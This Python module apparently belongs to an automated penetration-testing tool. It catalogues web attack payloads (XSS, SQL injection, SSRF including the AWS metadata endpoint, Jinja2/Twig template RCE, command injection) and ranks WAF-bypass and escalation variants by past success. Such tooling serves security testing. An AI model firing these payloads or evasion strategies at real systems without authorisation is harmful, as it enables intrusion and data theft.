"""Technique Genealogy — Maps the family tree of attack techniques.

Techniques don't exist in isolation — they form family trees:

    XSS Detection
    ├── alert(1)  ← basic
    ├── confirm(1)
    ├── prompt(1)
    ├── Event Handler XSS
    │   ├── onerror=alert(1)
    │   ├── onload=alert(1)  ← WAF bypass variant
    │   └── ontoggle=alert(1) ← newer, less detected
    ├── Template Literal XSS
    │   ├── `${alert(1)}`
    │   └── alert`1`  ← tagged template bypass
    └── Framework-Specific
        ├── Angular: {{constructor.constructor('alert(1)')()}}
        └── Vue: {{_c.constructor('alert(1)')()}}

This enables:
    - When technique A fails, suggest sibling technique B
    - When technique A succeeds, suggest descendant techniques
    - Track which technique families work on which tech stacks/WAFs
    - Build a knowledge base of evasion mutations
"""

from __future__ import annotations

import json
import logging
from collections import defaultdict
from dataclasses import dataclass, field
from pathlib import Path
from typing import Optional

logger = logging.getLogger("aegis.memory.technique_genealogy")


@dataclass
class Technique:
    """A single attack technique."""
    technique_id: str
    name: str
    category: str               # "xss", "sqli", "ssrf", etc.
    payload: str                # Example payload
    parent_id: str = ""         # Parent technique
    tags: list[str] = field(default_factory=list)  # "waf_bypass", "encoding", etc.
    description: str = ""
    # Performance tracking
    times_used: int = 0
    times_succeeded: int = 0
    times_blocked: int = 0
    effective_against: list[str] = field(default_factory=list)  # WAFs, tech stacks
    ineffective_against: list[str] = field(default_factory=list)

    @property
    def success_rate(self) -> float:
        return self.times_succeeded / self.times_used if self.times_used > 0 else 0.0

    def to_dict(self) -> dict:
        return {
            "id": self.technique_id,
            "name": self.name,
            "category": self.category,
            "payload": self.payload,
            "parent_id": self.parent_id,
            "tags": self.tags,
            "times_used": self.times_used,
            "times_succeeded": self.times_succeeded,
            "times_blocked": self.times_blocked,
            "success_rate": round(self.success_rate, 3),
            "effective_against": self.effective_against,
            "ineffective_against": self.ineffective_against,
        }


# ── Seed technique trees ────────────────────────────────────────────────

SEED_TECHNIQUES = [
    # XSS family
    Technique("xss-base", "Basic XSS", "xss", "<script>alert(1)</script>"),
    Technique("xss-img", "Image Error XSS", "xss", '<img src=x onerror=alert(1)>', parent_id="xss-base"),
    Technique("xss-svg", "SVG Onload XSS", "xss", "<svg onload=alert(1)>", parent_id="xss-base",
              tags=["waf_bypass"]),
    Technique("xss-details", "Details Toggle XSS", "xss", "<details open ontoggle=alert(1)>",
              parent_id="xss-base", tags=["waf_bypass", "newer"]),
    Technique("xss-template", "Template Literal XSS", "xss", "alert`1`", parent_id="xss-base",
              tags=["waf_bypass"]),
    Technique("xss-attr", "Attribute Breakout XSS", "xss", '"><img src=x onerror=alert(1)>',
              parent_id="xss-base"),
    Technique("xss-js-break", "JS String Break XSS", "xss", "'-alert(1)-'", parent_id="xss-base"),
    Technique("xss-math", "Math/MText XSS", "xss",
              "<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>",
              parent_id="xss-base", tags=["waf_bypass", "dom_clobbering"]),

    # SQLi family
    Technique("sqli-base", "Basic SQLi", "sqli", "' OR 1=1-- -"),
    Technique("sqli-union", "UNION SQLi", "sqli", "' UNION SELECT NULL-- -", parent_id="sqli-base"),
    Technique("sqli-blind-bool", "Boolean Blind SQLi", "sqli", "' AND 1=1-- -", parent_id="sqli-base"),
    Technique("sqli-blind-time", "Time Blind SQLi", "sqli", "' AND SLEEP(5)-- -",
              parent_id="sqli-base", tags=["timing"]),
    Technique("sqli-error", "Error-based SQLi", "sqli",
              "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))-- -", parent_id="sqli-base"),
    Technique("sqli-comment-space", "Comment Space SQLi", "sqli", "'/**/OR/**/1=1--",
              parent_id="sqli-base", tags=["waf_bypass"]),
    Technique("sqli-double-encode", "Double-Encoded SQLi", "sqli", "%2527%2520OR%25201%253D1--",
              parent_id="sqli-base", tags=["waf_bypass", "encoding"]),

    # SSRF family
    Technique("ssrf-base", "Basic SSRF", "ssrf", "http://127.0.0.1"),
    Technique("ssrf-aws", "AWS Metadata SSRF", "ssrf",
              "http://169.254.169.254/latest/meta-data/", parent_id="ssrf-base"),
    Technique("ssrf-ipv6", "IPv6 SSRF", "ssrf", "http://[::1]", parent_id="ssrf-base",
              tags=["waf_bypass"]),
    Technique("ssrf-decimal", "Decimal IP SSRF", "ssrf", "http://2130706433",
              parent_id="ssrf-base", tags=["waf_bypass"]),
    Technique("ssrf-dns", "DNS Rebinding SSRF", "ssrf", "http://rebind.127.0.0.1.nip.io",
              parent_id="ssrf-base", tags=["advanced"]),

    # SSTI family
    Technique("ssti-base", "Basic SSTI", "ssti", "{{7*7}}"),
    Technique("ssti-jinja", "Jinja2 SSTI", "ssti",
              "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
              parent_id="ssti-base", tags=["rce"]),
    Technique("ssti-twig", "Twig SSTI", "ssti", "{{_self.env.registerUndefinedFilterCallback('exec')}}",
              parent_id="ssti-base", tags=["rce"]),

    # Command injection family
    Technique("cmdi-base", "Basic Command Injection", "cmdi", "; id"),
    Technique("cmdi-pipe", "Pipe Command Injection", "cmdi", "| id", parent_id="cmdi-base"),
    Technique("cmdi-subshell", "Subshell Injection", "cmdi", "$(id)", parent_id="cmdi-base"),
    Technique("cmdi-backtick", "Backtick Injection", "cmdi", "`id`", parent_id="cmdi-base"),
    Technique("cmdi-newline", "Newline Injection", "cmdi", "%0aid", parent_id="cmdi-base",
              tags=["waf_bypass", "encoding"]),
]


class TechniqueGenealogy:
    """Maps the family tree of attack techniques.

    Usage:
        genealogy = TechniqueGenealogy(data_dir)
        
        # Record usage
        genealogy.record_use("xss-svg", success=True, context="cloudflare")
        genealogy.record_use("xss-base", success=False, context="cloudflare")
        
        # Get suggestions when a technique fails
        siblings = genealogy.get_siblings("xss-base")
        alternatives = genealogy.suggest_alternatives("xss-base", waf="cloudflare")
    """

    def __init__(self, data_dir: str = ""):
        self._techniques: dict[str, Technique] = {}
        self._data_dir = data_dir
        self._path = Path(data_dir) / "technique_genealogy.json" if data_dir else None

        # Seed with known technique families
        for t in SEED_TECHNIQUES:
            self._techniques[t.technique_id] = t

        if self._path and self._path.exists():
            self._load()

    # ── Usage tracking ───────────────────────────────────────────────────

    def record_use(self, technique_id: str, success: bool,
                    context: str = "", blocked: bool = False) -> None:
        """Record a technique usage and its outcome."""
        tech = self._techniques.get(technique_id)
        if not tech:
            return

        tech.times_used += 1
        if success:
            tech.times_succeeded += 1
            if context and context not in tech.effective_against:
                tech.effective_against.append(context)
        elif blocked:
            tech.times_blocked += 1
            if context and context not in tech.ineffective_against:
                tech.ineffective_against.append(context)

    def add_technique(self, technique_id: str, name: str, category: str,
                       payload: str, parent_id: str = "",
                       tags: list[str] = None) -> Technique:
        """Register a new technique (e.g., discovered via LLM mutation)."""
        tech = Technique(
            technique_id=technique_id,
            name=name,
            category=category,
            payload=payload,
            parent_id=parent_id,
            tags=tags or [],
        )
        self._techniques[technique_id] = tech
        return tech

    # ── Querying ─────────────────────────────────────────────────────────

    def get_technique(self, technique_id: str) -> Optional[Technique]:
        return self._techniques.get(technique_id)

    def get_children(self, technique_id: str) -> list[Technique]:
        """Get all direct children of a technique."""
        return [t for t in self._techniques.values() if t.parent_id == technique_id]

    def get_siblings(self, technique_id: str) -> list[Technique]:
        """Get techniques with the same parent (excluding self)."""
        tech = self._techniques.get(technique_id)
        if not tech or not tech.parent_id:
            return []
        return [t for t in self._techniques.values()
                if t.parent_id == tech.parent_id and t.technique_id != technique_id]

    def get_ancestors(self, technique_id: str) -> list[Technique]:
        """Get all ancestors up to the root."""
        ancestors = []
        tech = self._techniques.get(technique_id)
        while tech and tech.parent_id:
            parent = self._techniques.get(tech.parent_id)
            if parent:
                ancestors.append(parent)
                tech = parent
            else:
                break
        return ancestors

    def get_family(self, category: str) -> list[Technique]:
        """Get all techniques in a category."""
        return [t for t in self._techniques.values() if t.category == category]

    # ── Strategy suggestions ─────────────────────────────────────────────

    def suggest_alternatives(self, failed_technique_id: str,
                              waf: str = "",
                              tech_stack: str = "") -> list[Technique]:
        """Suggest alternative techniques when one fails.

        Strategy:
        1. Try siblings first (same parent, different approach)
        2. Then try techniques with "waf_bypass" tag
        3. Rank by success rate in similar contexts
        """
        failed = self._techniques.get(failed_technique_id)
        if not failed:
            return []

        candidates = []

        # Siblings
        siblings = self.get_siblings(failed_technique_id)
        candidates.extend(siblings)

        # WAF bypass variants in the same category
        if waf:
            bypasses = [t for t in self._techniques.values()
                        if t.category == failed.category
                        and "waf_bypass" in t.tags
                        and t.technique_id != failed_technique_id
                        and waf.lower() not in [x.lower() for x in t.ineffective_against]]
            candidates.extend(bypasses)

        # Children of the parent (other branches of the tree)
        if failed.parent_id:
            parent = self._techniques.get(failed.parent_id)
            if parent and parent.parent_id:
                # Go up one more level for broader alternatives
                grandparent_children = self.get_children(parent.parent_id)
                for gc in grandparent_children:
                    if gc.technique_id != parent.technique_id:
                        candidates.extend(self.get_children(gc.technique_id))

        # Deduplicate
        seen = {failed_technique_id}
        unique = []
        for c in candidates:
            if c.technique_id not in seen:
                seen.add(c.technique_id)
                unique.append(c)

        # Rank by success rate in context
        def rank_key(t: Technique) -> float:
            score = t.success_rate
            if waf and waf.lower() in [x.lower() for x in t.effective_against]:
                score += 0.3
            if waf and waf.lower() in [x.lower() for x in t.ineffective_against]:
                score -= 0.5
            if "waf_bypass" in t.tags:
                score += 0.1
            return score

        unique.sort(key=rank_key, reverse=True)
        return unique[:10]

    def suggest_escalation(self, successful_technique_id: str) -> list[Technique]:
        """Suggest escalation techniques after a technique succeeds.

        When basic XSS works, suggest stealing cookies, keylogging, etc.
        When basic SQLi works, suggest UNION extraction, RCE escalation, etc.
        """
        tech = self._techniques.get(successful_technique_id)
        if not tech:
            return []

        # Get children (more advanced variants)
        children = self.get_children(successful_technique_id)

        # Also get techniques tagged "rce" or "escalation" in same category
        escalation = [t for t in self._techniques.values()
                      if t.category == tech.category
                      and any(tag in t.tags for tag in ["rce", "escalation", "advanced"])
                      and t.technique_id != successful_technique_id]

        return children + escalation

    # ── Stats ────────────────────────────────────────────────────────────

    def get_stats(self) -> dict:
        by_category: dict[str, int] = defaultdict(int)
        total_used = 0
        total_success = 0

        for t in self._techniques.values():
            by_category[t.category] += 1
            total_used += t.times_used
            total_success += t.times_succeeded

        return {
            "total_techniques": len(self._techniques),
            "by_category": dict(by_category),
            "total_uses": total_used,
            "total_successes": total_success,
            "overall_success_rate": total_success / total_used if total_used else 0.0,
        }

    def to_llm_context(self, category: str = "", top_n: int = 10) -> str:
        """Render technique genealogy as LLM context."""
        lines = [f"=== TECHNIQUE GENEALOGY ({len(self._techniques)} techniques) ==="]

        techs = list(self._techniques.values())
        if category:
            techs = [t for t in techs if t.category == category]

        # Show top performers
        used = [t for t in techs if t.times_used > 0]
        used.sort(key=lambda t: t.success_rate, reverse=True)

        if used:
            lines.append(f"\nTop performing techniques:")
            for t in used[:top_n]:
                lines.append(
                    f"  [{t.category}] {t.name}: {t.success_rate:.0%} success "
                    f"({t.times_succeeded}/{t.times_used})"
                )
                if t.effective_against:
                    lines.append(f"    Effective against: {', '.join(t.effective_against[:3])}")

        return "\n".join(lines)

    # ── Persistence ──────────────────────────────────────────────────────

    def save(self) -> None:
        if not self._path:
            return
        data = {tid: t.to_dict() for tid, t in self._techniques.items()
                if t.times_used > 0}  # Only save used techniques
        self._path.parent.mkdir(parents=True, exist_ok=True)
        self._path.write_text(json.dumps(data, indent=2))

    def _load(self) -> None:
        try:
            data = json.loads(self._path.read_text())
            for tid, td in data.items():
                if tid in self._techniques:
                    # Merge usage stats with seed technique
                    tech = self._techniques[tid]
                    tech.times_used = td.get("times_used", 0)
                    tech.times_succeeded = td.get("times_succeeded", 0)
                    tech.times_blocked = td.get("times_blocked", 0)
                    tech.effective_against = td.get("effective_against", [])
                    tech.ineffective_against = td.get("ineffective_against", [])
                else:
                    # Custom technique discovered at runtime
                    self._techniques[tid] = Technique(
                        technique_id=tid,
                        name=td.get("name", tid),
                        category=td.get("category", ""),
                        payload=td.get("payload", ""),
                        parent_id=td.get("parent_id", ""),
                        tags=td.get("tags", []),
                        times_used=td.get("times_used", 0),
                        times_succeeded=td.get("times_succeeded", 0),
                        times_blocked=td.get("times_blocked", 0),
                        effective_against=td.get("effective_against", []),
                        ineffective_against=td.get("ineffective_against", []),
                    )
        except Exception as e:
            logger.warning(f"TechniqueGenealogy load failed: {e}")
